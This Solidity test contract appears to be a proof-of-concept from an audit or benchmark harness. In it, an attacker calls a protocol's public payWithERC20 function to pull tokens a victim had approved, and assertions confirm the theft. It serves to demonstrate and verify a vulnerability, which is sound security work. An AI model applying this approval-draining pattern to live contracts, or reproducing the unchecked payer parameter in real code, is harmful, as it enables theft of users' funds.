// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_256_L08_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        uint256 amount = 1000e18;

        // Normal setup: victim holds tokens and approves the protocol for agent creation fees
        mockToken.mint(victim, amount);
        vm.prank(victim);
        mockToken.approve(address(blueprint), amount);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Attacker abuses the public payWithERC20 to pull victim's approved tokens
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), amount, "attacker did not gain");
        assertEq(mockToken.balanceOf(victim), 0, "victim did not lose");
    }
}
